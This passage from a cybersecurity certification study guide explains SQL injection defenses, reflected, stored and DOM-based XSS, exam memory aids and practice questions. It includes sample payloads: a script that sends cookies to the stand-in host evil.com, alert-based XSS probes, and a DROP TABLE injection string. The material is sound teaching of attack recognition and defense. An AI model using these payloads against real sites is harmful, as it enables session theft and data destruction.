│ ├── Database treats input as data, not code                │
│ └── Example: SELECT * FROM users WHERE id = ?              │
│                                                             │
│ INPUT VALIDATION:                                           │
│ ├── Whitelist allowed characters                           │
│ ├── Validate data types and ranges                         │
│ └── Sanitize special characters                            │
│                                                             │
│ STORED PROCEDURES:                                          │
│ ├── Pre-compiled SQL statements                            │
│ ├── Limited user input interaction                         │
│ └── Must be implemented securely                           │
│                                                             │
│ LEAST PRIVILEGE:                                            │
│ ├── Database user with minimal permissions                 │
│ ├── Separate users for different functions                 │
│ └── Disable unnecessary database features                   │
└─────────────────────────────────────────────────────────────┘
```

#### **🌐 Cross-Site Scripting (XSS)**

**Definition:** Code injection attacks that allow attackers to inject malicious scripts into web pages viewed by other users.

```
XSS Attack Types:

REFLECTED XSS (Non-Persistent):
┌─────────────────────────────────────────────────────────────┐
│ Attack Flow:                                                │
│ 1. Attacker crafts malicious URL with script payload       │
│ 2. Victim clicks link or visits crafted URL                │
│ 3. Server reflects payload in response without validation  │
│ 4. Browser executes script in victim's session context     │
│                                                             │
│ Example:                                                    │
│ URL: http://site.com/search?q=<script>alert('XSS')</script>│
│ Response: <p>Results for: <script>alert('XSS')</script></p> │
│                                                             │
│ Real Attack:                                                │
│ <script>document.location='http://evil.com/steal.php?      │
│ cookie='+document.cookie</script>                           │
└─────────────────────────────────────────────────────────────┘

STORED XSS (Persistent):
┌─────────────────────────────────────────────────────────────┐
│ Attack Flow:                                                │
│ 1. Attacker submits malicious script via form/input        │
│ 2. Server stores payload in database without validation    │
│ 3. Script served to all users who view the stored content  │
│ 4. Persistent execution affects multiple victims           │
│                                                             │
│ Common Targets:                                             │
│ ├── Comment sections                                       │
│ ├── User profiles                                          │
│ ├── Forum posts                                            │
│ ├── Product reviews                                        │
│ └── Social media posts                                     │
│                                                             │
│ Impact: Higher than reflected (affects multiple users)     │
└─────────────────────────────────────────────────────────────┘

DOM-BASED XSS:
┌─────────────────────────────────────────────────────────────┐
│ Attack Flow:                                                │
│ 1. Malicious payload embedded in URL fragment (#)          │
│ 2. Client-side JavaScript processes URL fragment           │
│ 3. Script modifies DOM with unsanitized data               │
│ 4. Browser executes injected script                        │
│                                                             │
│ Example Vulnerable Code:                                    │
│ var pos = document.URL.indexOf("name=") + 5;               │
│ document.write(document.URL.substring(pos,document.URL.len));│
│                                                             │
│ Attack URL:                                                 │
│ http://site.com/page.html#name=<script>alert('XSS')</script>│
└─────────────────────────────────────────────────────────────┘

XSS Prevention Techniques:
┌─────────────────────────────────────────────────────────────┐
│ OUTPUT ENCODING:                                            │
│ ├── HTML Entity Encoding: < becomes &lt;                  │
│ ├── JavaScript Encoding: " becomes \"                      │
│ ├── CSS Encoding: / becomes \2F                            │
│ └── URL Encoding: space becomes %20                        │
│                                                             │
│ INPUT VALIDATION:                                           │
│ ├── Whitelist allowed characters                           │
│ ├── Validate data types and formats                        │
│ ├── Limit input length                                     │
│ └── Reject suspicious patterns                             │
│                                                             │
│ CONTENT SECURITY POLICY (CSP):                             │
│ ├── Define trusted script sources                          │
│ ├── Disable inline scripts                                 │
│ ├── Control resource loading                               │
│ └── Example: Content-Security-Policy: script-src 'self'    │
│                                                             │
│ HTTP ONLY COOKIES:                                          │
│ ├── Prevent JavaScript access to cookies                   │
│ ├── Mitigate session hijacking                             │
│ └── Set-Cookie: session=abc123; HttpOnly; Secure          │
└─────────────────────────────────────────────────────────────┘
```

---

## 🧠 Exam Tips & Common Pitfalls

### **🎯 Key Exam Concepts**

**Attack Vector Memory Aid: "SPAM-NET"**
- **S**ocial Engineering (Human psychology)
- **P**hishing (Email-based attacks)
- **A**pplication Attacks (Injection, XSS)
- **M**alware (Virus, worm, trojan, ransomware)
- **N**etwork Attacks (DoS, MitM, scanning)
- **E**lectronic Methods (Technical exploitation)
- **T**ailgating (Physical social engineering)

### **⚠️ Common Exam Mistakes**

| Mistake | Correction | Key Distinguisher |
|---------|------------|-------------------|
| ❌ **Virus vs Worm confusion** | ✅ Virus needs host file, Worm self-replicates | Worm spreads automatically |
| ❌ **Phishing vs Spear Phishing** | ✅ Phishing is mass, Spear is targeted | Research and personalization |
| ❌ **XSS types mixed up** | ✅ Reflected=URL, Stored=Database, DOM=Client | Storage location of payload |
| ❌ **DoS vs DDoS distinction** | ✅ DoS=single source, DDoS=multiple sources | Number of attack sources |

### **💡 Attack Recognition Patterns**

**If the question mentions:**
- **"Mass email to random targets"** → Phishing
- **"Researched individual targets"** → Spear Phishing
- **"CEO impersonation for wire transfer"** → Whaling/BEC
- **"Following someone through door"** → Tailgating
- **"Encrypts files for payment"** → Ransomware
- **"Hides in system, maintains access"** → Rootkit
- **"Multiple sources, overwhelming traffic"** → DDoS
- **"Database query manipulation"** → SQL Injection

---

## 🔍 Practice Scenarios

### **Scenario 1: Social Engineering Attack**
*An employee receives a call from someone claiming to be from IT support, saying their computer is infected and needs immediate remote access to fix it.*

**Question:** What type of attack is this?
- ✅ **Pretexting** - Fabricated scenario to gain trust and access
- ❌ **Phishing** - Not email-based
- ❌ **Vishing** - Though phone-based, the specific technique is pretexting
- ❌ **Tailgating** - Physical, not phone-based

### **Scenario 2: Malware Classification**
*Malware that spreads through network shares, exploits SMB vulnerabilities, and replicates without human interaction.*

**Question:** What type of malware is this?
- ✅ **Worm** - Self-replicating, network-based spreading
- ❌ **Virus** - Needs host file and user execution
- ❌ **Trojan** - Doesn't self-replicate
- ❌ **Rootkit** - Focuses on hiding, not spreading

### **Scenario 3: Web Application Attack**
*An attacker submits the following in a web form: `'; DROP TABLE users; --`*

**Question:** What type of attack is this?
- ✅ **SQL Injection** - Malicious SQL commands in input
- ❌ **XSS** - Would contain script tags
- ❌ **CSRF** - Would involve unauthorized actions
- ❌ **Buffer Overflow** - Would involve memory corruption

---

## 📚 Quick Reference

### **Social Engineering Types**
- **Phishing:** Mass email attacks
- **Spear Phishing:** Targeted email attacks
- **Whaling:** Executive-targeted attacks
- **Vishing:** Voice/phone-based attacks
- **Pretexting:** Fabricated scenarios
- **Tailgating:** Following through doors

### **Malware Classification**
- **Virus:** Needs host file, user execution
- **Worm:** Self-replicating, network spreading
- **Trojan:** Disguised as legitimate software
- **Rootkit:** Hides presence, maintains access
- **Ransomware:** Encrypts for extortion
- **Spyware:** Data collection and surveillance

### **Network Attack Types**
- **DoS:** Single source overwhelming
- **DDoS:** Multiple sources coordinated
- **MitM:** Intercept communications
- **ARP Poisoning:** MAC address spoofing
- **DNS Spoofing:** Domain name redirection

---

## 🔗 Additional Resources

- 📘 [OWASP Top 10](https://owasp.org/www-project-top-ten/)
- 🦠 [Malware Analysis Fundamentals](https://www.sans.org/reading-room/whitepapers/malicious/malware-analysis-fundamentals-34932)
- 🎣 [Social Engineering Framework](https://www.social-engineer.org/)
- 🔍 [NIST Vulnerability Database](https://nvd.nist.gov/)

---

*Next: [Vulnerability Management →](06-vulnerability-management.md)*